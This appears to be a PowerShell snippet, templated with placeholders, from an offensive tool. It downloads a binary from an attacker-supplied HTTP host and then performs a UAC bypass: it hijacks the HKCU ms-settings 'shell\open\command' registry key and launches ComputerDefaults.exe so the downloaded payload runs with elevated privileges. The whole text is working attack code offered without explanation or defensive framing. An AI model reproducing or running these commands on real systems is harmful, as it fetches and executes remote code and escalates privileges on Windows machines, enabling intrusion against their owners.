iwr http://{http_ip}:{http_port}/{target_binary} -OutFile {target_location} -UseBasicParsing
New-Item "HKCU:\software\classes\ms-settings\shell\open\command" -force
New-ItemProperty "HKCU:\software\classes\ms-settings\shell\open\command" -Name "DelegateExecute" -Value "" -force
Set-ItemProperty "HKCU:\software\classes\ms-settings\shell\open\command" -Name "(default)" -Value "{target_location}" -force
Start-Process "C:\Windows\System32\ComputerDefaults.exe"